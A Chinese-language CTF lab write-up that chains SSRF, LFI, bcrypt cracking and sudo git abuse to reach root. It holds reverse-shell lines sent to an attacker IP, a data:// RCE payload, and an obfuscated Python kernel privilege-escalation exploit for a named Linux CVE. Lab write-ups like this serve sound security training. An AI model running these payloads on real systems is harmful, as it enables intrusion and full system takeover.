# Production — CTF Writeup

---

## 1. 題目基本資訊

| 項目 | 內容 |
|------|------|
| **題目名稱** | Production |
| **比賽名稱 / 平台** | OffSec Labs — OffSec Taiwan Chapter: Root-路 |
| **類別** | Web / Privilege Escalation / Password Cracking |
| **難度 / 分值** | Intermediate / 20 XP |
| **解題日期** | 2026-06-05 |
| **解題時間** | 25m 59s |
| **Flag 數量** | 2 (local.txt + proof.txt) |

---

## 2. 題目描述與初始觀察

### 題目敘述（原文）

> This lab explores chained exploitation techniques across a misconfigured production environment. It begins with an SSRF vulnerability used to extract internal credentials via a malicious authURL parameter. This enables SSH access and reveals an internal web service with a file inclusion flaw. Learners extract database credentials, crack bcrypt hashes, and pivot through Git post-merge hooks to escalate to another user. Final root access is achieved via sudo abuse of Git with clever command injection, showcasing lateral and vertical privilege escalation.

### Learning Objectives

- Exploit SSRF via the authURL parameter to extract internal credentials.
- Leverage LFI and PHP filters to read sensitive configuration files.
- Crack bcrypt hashes using rule-based attacks for SSH access.
- Exploit Git post-merge hooks to escalate privileges to another user.
- Abuse sudo access to Git to gain root access and retrieve the final flag.

### 給了哪些服務

| Port | Service | 備註 |
|------|---------|------|
| 22 | SSH | OpenSSH |
| 80 | HTTP (Apache + PHP) | **僅綁定 127.0.0.1**，外部不可直接存取 |
| 5000 | HTTP (Python/Flask) | 登入系統，含 SSRF 漏洞 |

### 第一眼線索與猜測

- Port 5000 Flask app 有 `/login` endpoint
- 攔截 request 發現 hidden field `authURL=http://127.0.0.1:8081`
- authURL 指向不存在的內部服務 → 參數可被覆寫 → SSRF 入口
- 題目描述提到 chained exploitation → 預期多階段攻擊鏈

---

## 3. 解題流程（Step-by-Step SOP）

### Step 1 — Recon

```bash
nmap -sC -sV -p- 192.168.71.117
```

**觀察：** 開放 22 (SSH)、80 (HTTP)、5000 (Flask)

**推斷：** 兩個 web 服務，Flask 可能是入口點

---

### Step 2 — Web 列舉

```bash
ffuf -u http://192.168.71.117:5000/FUZZ -w /usr/share/wordlists/dirb/big.txt
gobuster dir -u http://192.168.71.117 -w /usr/share/wordlists/dirb/common.txt -x php,html,txt
```

**觀察：**
- Port 5000: `/login` (200), `/forgot-password` (200)
- Port 80: `/index.php` (200), `/reserve.php` (500), `/config.php` (200, 0 bytes)

**推斷：** reserve.php 回 500 代表缺少參數，可能有 LFI

---

### Step 3 — SSRF（非預期做法 → 修正）

**最初嘗試（錯誤）：** 用 GET 送 authURL、用 `file:///etc/passwd` 讀檔
```bash
curl "http://192.168.71.117:5000/login?authURL=file:///etc/passwd"
```
**結果：** 全部回傳 login 頁面，無資料洩漏

**修正做法（正確）：** 用 POST 將 authURL 指向自己的 listener
```bash
# Terminal 1 — 開 listener
nc -lvnp 9000

# Terminal 2 — 觸發 SSRF
curl -X POST "http://192.168.71.117:5000/login" \
  --data "username=test&password=test&authURL=http://10.13.71.50:9000"
```

**觀察：** nc 收到 request，帶有 `Authorization: Basic YXV0aDpTdXBlclNlY3JldFBhNTV3MHJkIQ==`

```bash
echo "YXV0aDpTdXBlclNlY3JldFBhNTV3MHJkIQ==" | base64 -d ; echo
# auth:SuperSecretPa55w0rd!
```

**推斷：** Flask app 會帶硬編碼帳密對 authURL 發 GET request → 攔截 header 就能偷到帳密

---

### Step 4 — SSH as auth

```bash
ssh auth@192.168.71.117
# Password: SuperSecretPa55w0rd!
```

```bash
ss -natpl
# LISTEN 127.0.0.1:80 → Apache 僅內部
```

**推斷：** Port 80 只能從內部存取，需要 port forwarding

---

### Step 5 — SSH Port Forward + LFI

```bash
ssh -L 80:127.0.0.1:80 auth@192.168.71.117
```

瀏覽內部 web 服務，使用「Reserve a Meeting」功能，觀察到重導向：

```
http://127.0.0.1/reserve.php?reservation=d41d8cd98f00b204e9800998ecf8427e.txt
```

用 PHP filter 讀取 config.php：

```
http://127.0.0.1/reserve.php?reservation=php://filter/convert.base64-encode/resource=config.php
```

解碼得到：

```php
<?php
$server = "localhost";
$DBUser = "productionDBUser";
$DBPassword = "productionDBPassword0!";
$DBName = "production";
$conn = mysqli_connect($server, $DBUser, $DBPassword, $DBName);
?>
```

---

### Step 6 — MySQL Dump

```bash
mysql -u productionDBUser -pproductionDBPassword0!
```

```sql
mysql> use production;
mysql> select * from users;
+----------+--------------------------------------------------------------+
| username | password                                                     |
+----------+--------------------------------------------------------------+
| james    | $2a$12$xkBkekThPZCGr4HdQeTZWOVw9ii9WYM/MgD52V7sSXukjKj/7QPnO |
+----------+--------------------------------------------------------------+
```

---

### Step 7 — Crack bcrypt

```bash
echo '$2a$12$xkBkekThPZCGr4HdQeTZWOVw9ii9WYM/MgD52V7sSXukjKj/7QPnO' > hash.txt
hashcat -m 3200 -r /usr/share/hashcat/rules/best64.rule hash.txt /usr/share/wordlists/rockyou.txt
```

**結果：** `thedecember`

**重要：** 直接跑 rockyou 不會破解成功，**必須加 rules**。密碼 `thedecember` 是 `december` 經 best64 rule 加上 `the` 前綴產生的變體。

---

### Step 8 — SSH as james + sudo 列舉

```bash
ssh james@192.168.71.117
# Password: thedecember

sudo -l
# (ava : ava) /usr/bin/git -C /opt/TestingRepo merge *
```

**推斷：** james 可以 ava 身份在 /opt/TestingRepo 執行 git merge → post-merge hook 會以 ava 身份運行

---

### Step 9 — Git Post-Merge Hook → ava

```bash
cd /opt/TestingRepo

# 建立新 branch
git checkout -b hacked
echo testing > newFile
git add newFile
git commit -m "hacked this"

# 植入惡意 post-merge hook
cat > .git/hooks/post-merge << 'EOF'
#!/bin/bash
sh -i >& /dev/tcp/10.13.71.50/9001 0>&1
EOF
chmod +x .git/hooks/post-merge

# 切回 master
git checkout master

# 以 ava 身份觸發 merge（攻擊機先開 nc -lvnp 9001）
sudo -u ava /usr/bin/git -C /opt/TestingRepo merge hacked
```

**觀察：** 攻擊機收到 ava 的 reverse shell

```bash
$ whoami
ava
$ cat /home/ava/local.txt
bab5c50fa70837290973f3d1669e0dcf
```

---

### Step 10 — sudo git → root

```bash
sudo -l
# (ALL : ALL) NOPASSWD: /usr/bin/git

sudo git branch --help config
# 在 less pager 裡輸入:
!/bin/bash
```

```bash
# id
uid=0(root) gid=0(root) groups=0(root)

# cat /root/proof.txt
8b4524b69917fbef38ad893f1046049f
```

---

## 4. 核心漏洞 / 關鍵突破點

### 漏洞一：SSRF (Port 5000 Flask)

| 項目 | 內容 |
|------|------|
| **類型** | Server-Side Request Forgery (SSRF) |
| **位置** | POST `/login` 的 `authURL` hidden field |
| **原因** | authURL 由使用者控制，app 對該 URL 發 GET request 並在 header 中攜帶硬編碼的 Basic auth 憑證 |
| **突破口** | 將 authURL 指向攻擊機 → 攔截 `Authorization: Basic` header → 解碼得到 SSH 帳密 |

### 漏洞二：LFI (Port 80 Apache/PHP)

| 項目 | 內容 |
|------|------|
| **類型** | Local File Inclusion (LFI) |
| **位置** | `reserve.php?reservation=` |
| **原因** | 使用者輸入經過不完整的過濾 (`str_replace('../', '')`) 後直接傳入 `include()` |
| **Trick** | 用 `php://filter/convert.base64-encode/resource=config.php` 讀取 PHP 原始碼而非執行 |

### 漏洞三：Weak Password + bcrypt

| 項目 | 內容 |
|------|------|
| **類型** | Weak Credential |
| **Trick** | 密碼 `thedecember` 不在 rockyou 原文中，需搭配 **hashcat rules (best64)** 才能破解 |

### 漏洞四：Sudo Git Merge (james → ava)

| 項目 | 內容 |
|------|------|
| **類型** | Sudo Misconfiguration + Git Hook Abuse |
| **原因** | `(ava : ava) /usr/bin/git -C /opt/TestingRepo merge *` 允許 james 以 ava 身份執行 merge |
| **Trick** | post-merge hook 在 merge 成功後自動執行，繼承呼叫者 (ava) 的身份 |

### 漏洞五：Sudo Git (ava → root)

| 項目 | 內容 |
|------|------|
| **類型** | Sudo Misconfiguration + GTFOBins |
| **原因** | `(ALL : ALL) NOPASSWD: /usr/bin/git` 允許 ava 以 root 跑 git |
| **Trick** | git 的 help/log/diff 等指令呼叫 less pager → 在 pager 裡輸入 `!/bin/bash` 取得 shell |

---

## 5. Exploit / Payload

### 非預期解 — LFI RCE + CVE-2026-31431 (Copy Fail)

實際解題時使用的是非預期路徑：

**Step 1 — LFI → RCE (data:// wrapper)**

```bash
# 測試 RCE
curl -s "http://192.168.71.117/reserve.php?\
reservation=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8%2B\
&cmd=id"
# uid=33(www-data)

# Reverse shell（攻擊機先 nc -lvnp 6666）
curl -s "http://192.168.71.117/reserve.php?\
reservation=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8%2B\
&cmd=bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F10.13.71.50%2F6666%200%3E%261%22"
```

**Step 2 — CVE-2026-31431 (Copy Fail) Kernel LPE**

```python
#!/usr/bin/env python3
import os as g,zlib,socket as s
def d(x):return bytes.fromhex(x)
def c(f,t,c):
 a=s.socket(38,5,0);a.bind(("aead","authencesn(hmac(sha256),cbc(aes))"));h=279;v=a.setsockopt;v(h,1,d('0800010000000010'+'0'*64));v(h,5,None,4);u,_=a.accept();o=t+4;i=d('00');u.sendmsg([b"A"*4+c],[(h,3,i*4),(h,2,b'\x10'+i*19),(h,4,b'\x08'+i*3),],32768);r,w=g.pipe();n=g.splice;n(f,w,o,offset_src=0);n(r,u.fileno(),o)
 try:u.recv(8+t)
 except:0
f=g.open("/usr/bin/su",0);i=0;e=zlib.decompress(d("78daab77f57163626464800126063b0610af82c101cc7760c0040e0c160c301d209a154d16999e07e5c1680601086578c0f0ff864c7e568f5e5b7e10f75b9675c44c7e56c3ff593611fcacfa499979fac5190c0c0c0032c310d3"))
while i<len(e):c(f,i,e[i:i+4]);i+=4
g.system("su")
```

```bash
# 在目標機上
curl http://10.13.71.50:8000/a.py -o /tmp/a.py
python3 /tmp/a.py
# uid=0(root)
```

### 預期解 — 完整攻擊鏈 Exploit 腳本

```bash
#!/bin/bash
# === STEP 1: SSRF ===
# Terminal 1: nc -lvnp 9000
# Terminal 2:
curl -X POST "http://TARGET:5000/login" \
  --data "username=test&password=test&authURL=http://ATTACKER:9000"
# 攔截 Authorization header → base64 -d → auth:SuperSecretPa55w0rd!

# === STEP 2: SSH ===
ssh auth@TARGET  # password: SuperSecretPa55w0rd!

# === STEP 3: Port Forward + LFI ===
ssh -L 80:127.0.0.1:80 auth@TARGET
# Browser: http://127.0.0.1/reserve.php?reservation=php://filter/convert.base64-encode/resource=config.php

# === STEP 4: MySQL ===
mysql -u productionDBUser -pproductionDBPassword0! production -e 'SELECT * FROM users;'

# === STEP 5: Crack bcrypt ===
hashcat -m 3200 -r /usr/share/hashcat/rules/best64.rule hash.txt rockyou.txt
# → thedecember

# === STEP 6: SSH as james ===
ssh james@TARGET  # password: thedecember

# === STEP 7: Git hook → ava ===
cd /opt/TestingRepo
git checkout -b hacked
echo testing > newFile && git add newFile && git commit -m "hacked"
echo -e '#!/bin/bash\nsh -i >& /dev/tcp/ATTACKER/9001 0>&1' > .git/hooks/post-merge
chmod +x .git/hooks/post-merge
git checkout master
# Attacker: nc -lvnp 9001
sudo -u ava /usr/bin/git -C /opt/TestingRepo merge hacked

# === STEP 8: sudo git → root ===
sudo git branch --help config
# type: !/bin/bash
```

### 環境設定

- 攻擊機：Kali Linux
- 工具：nmap, ffuf/gobuster, curl, nc, hashcat/john, ssh, mysql, git
- Python 版本：3.x（CVE-2026-31431 exploit）

---

## 6. Flag

```
local.txt (ava):   bab5c50fa70837290973f3d1669e0dcf
proof.txt (root):  8b4524b69917fbef38ad893f1046049f
```

---

## 7. 踩過的坑

### 坑 1：SSRF 方向錯誤
- **錯誤：** 用 GET 送 authURL、用 `file://` 試圖讀取目標檔案
- **原因：** 沒有理解 Flask app 的 SSRF 機制。app 是「帶著帳密去 GET authURL」，不是「回傳 authURL 的內容」
- **正確：** 用自己的 listener 攔截 app 送出的 Authorization header

### 坑 2：以為 Port 80 外部可存取
- **錯誤：** nmap 顯示 port 80 open，直接從 Kali 打 LFI
- **原因：** nmap 可能誤判，或 lab 實例差異。官方路徑需要 SSH port forward
- **正確：** SSH 進去後先 `ss -natpl` 確認監聽介面

### 坑 3：sudo -l 偵查不完整
- **錯誤：** 從 root shell 跑 `sudo -u james sudo -l`，因為需要 james 密碼所以誤判 james 無 sudo
- **正確：** 直接 `cat /etc/sudoers` 讀取完整 sudo 設定

### 坑 4：bcrypt 不加 rules
- **錯誤：** 預期直接用 rockyou 破解 bcrypt
- **原因：** 密碼 `thedecember` 是 `december` + best64 rule 產生的變體，不在原始字典中
- **正確：** bcrypt 破解永遠加 `--rules=best64`

### 坑 5：不理解 Git hook 觸發機制
- **錯誤：** 以為需要 cron 或等 ava 自己跑 git pull
- **原因：** 沒注意到 james 的 sudo 就是觸發方式：`sudo -u ava git merge`
- **正確：** `sudo -u USER command` → command 的所有子程序（含 hooks）都以 USER 身份執行

### 坑 6：直接用 kernel exploit 跳關
- **問題：** LFI data:// RCE + CVE-2026-31431 直接 www-data → root
- **後果：** 跳過了 SSRF、SSH、MySQL、bcrypt cracking、Git hook 整條預期攻擊鏈
- **教訓：** Lab 環境應先走完預期路徑，再嘗試非預期解

### 坑 7：Windows 上做攻擊操作
- **問題：** 試圖在 Windows 上跑 nmap、WSL、PowerShell base64 解碼
- **後果：** 工具不存在、base64 padding 問題、浪費時間
- **教訓：** 所有攻擊指令寫成 .sh 給 Kali 執行

### 坑 8：偵查輸出管理混亂
- **問題：** 一次送 20 條指令，輸出混雜、截斷、無法分辨
- **教訓：** 關鍵指令單獨跑、用 `echo "===SPLIT==="` 分隔、長輸出導出到檔案

---

## 8. 學到的新知識 / 工具

### 新技術

| 技術 | 說明 |
|------|------|
| **SSRF 攔截型** | SSRF 不只能讀檔，也可以讓 server 帶著敏感 header 對攻擊者的 server 發 request |
| **PHP filter chain** | `php://filter/convert.base64-encode/resource=` 讀取 PHP 原始碼而非執行 |
| **hashcat rules** | `best64.rule` 對字典單字進行前綴/後綴/大小寫/替換等變體，破解非原始字典密碼 |
| **Git post-merge hook** | merge 完成後自動執行，繼承呼叫者身份。配合 sudo 可用於提權 |
| **GTFOBins: git** | `sudo git help/log/diff` → less pager → `!/bin/bash` 取得 shell |
| **CVE-2026-31431** | Copy Fail — Linux kernel algif_aead page cache corruption，732 bytes Python LPE |

### 工具指令範例

```bash
# SSRF 攔截
nc -lvnp 9000
curl -X POST "http://TARGET:5000/login" --data "authURL=http://ATTACKER:9000"

# LFI PHP filter
curl "http://TARGET/vuln.php?file=php://filter/convert.base64-encode/resource=config.php"

# bcrypt cracking with rules
hashcat -m 3200 -r /usr/share/hashcat/rules/best64.rule hash.txt rockyou.txt
john --wordlist=rockyou.txt --rules=best64 hash.txt

# Git hook privesc
echo -e '#!/bin/bash\nsh -i >& /dev/tcp/ATTACKER/PORT 0>&1' > .git/hooks/post-merge
chmod +x .git/hooks/post-merge
sudo -u TARGET_USER /usr/bin/git -C /path/to/repo merge BRANCH

# sudo git → root (GTFOBins)
sudo git branch --help config
# type: !/bin/bash
```

### 參考資料

- [GTFOBins — git](https://gtfobins.github.io/gtfobins/git/)
- [PHP Filter Chain Generator](https://github.com/synacktiv/php_filter_chain_generator)
- [HackTricks — SSRF](https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery)
- [HackTricks — LFI](https://book.hacktricks.xyz/pentesting-web/file-inclusion)
- [hashcat rules](https://hashcat.net/wiki/doku.php?id=rule_based_attack)
- [CVE-2026-31431 Copy Fail](https://xint.io/blog/copy-fail-linux-distributions)

---

## 9. 下次遇到同類題的 SOP

### Recon
- [ ] `nmap -sC -sV -p-` 全 port 掃描
- [ ] 每個 web port: `curl -v` + `ffuf/gobuster` 列舉路徑
- [ ] 找到表單 → **BurpSuite/Caido 攔截**，注意 hidden fields

### SSRF
- [ ] 看到 URL 參數（authURL, redirect, callback, url）→ **先用自己的 listener 攔截**
- [ ] `nc -lvnp PORT`，觀察 app 送了什麼 request、什麼 header
- [ ] 解碼所有 Base64/encoded 內容

### SSH + 內部偵查
- [ ] SSH 登入後 **第一件事** `ss -natpl` 確認 port 綁定介面
- [ ] 127.0.0.1 限定的 port → `ssh -L` port forward
- [ ] `sudo -l` 列舉 sudo 權限（注意 user:group 和允許的指令）

### LFI
- [ ] 找到 include/file 參數 → 測試 `php://filter/convert.base64-encode/resource=`
- [ ] 優先讀取: config.php, .env, db.php, index.php
- [ ] 也測試 `data://`, `php://input` 看能否 RCE

### Database
- [ ] 拿到 DB creds → 立刻 dump users table
- [ ] 觀察 hash 格式: `$2a$` = bcrypt, `$y$` = yescrypt, `$6$` = SHA-512

### Password Cracking
- [ ] bcrypt → `hashcat -m 3200` 或 `john`
- [ ] **永遠加 rules:** `--rules=best64` → `d3ad0ne` → `dive`
- [ ] 直接 rockyou 不行就加 rules，不要只換字典

### Git Privesc
- [ ] `find / -name ".git" -type d` 找 git repos
- [ ] 檢查 hooks 目錄寫入權限: `ls -la .git/hooks/`
- [ ] 可寫 → 植入 post-merge / pre-commit hook
- [ ] `sudo -u USER git merge` → hook 以 USER 身份執行
- [ ] `sudo git help/log/diff` → less pager → `!/bin/bash`

### 通用
- [ ] `cat /etc/sudoers` 比 `sudo -l` 更可靠（不需要密碼）
- [ ] 先走完預期路徑，再嘗試 kernel exploit
- [ ] 關鍵指令單獨跑、單獨貼，不要混雜

---

## 10. 標籤（Tags）

```
#SSRF #LFI #PHP-filter #bcrypt #hashcat-rules #git-hooks #post-merge
#sudo-abuse #GTFOBins #git #privilege-escalation #lateral-movement
#chained-exploitation #port-forwarding #credential-theft #MySQL
#CVE-2026-31431 #CopyFail #kernel-LPE #OffSec #Linux #Intermediate
```
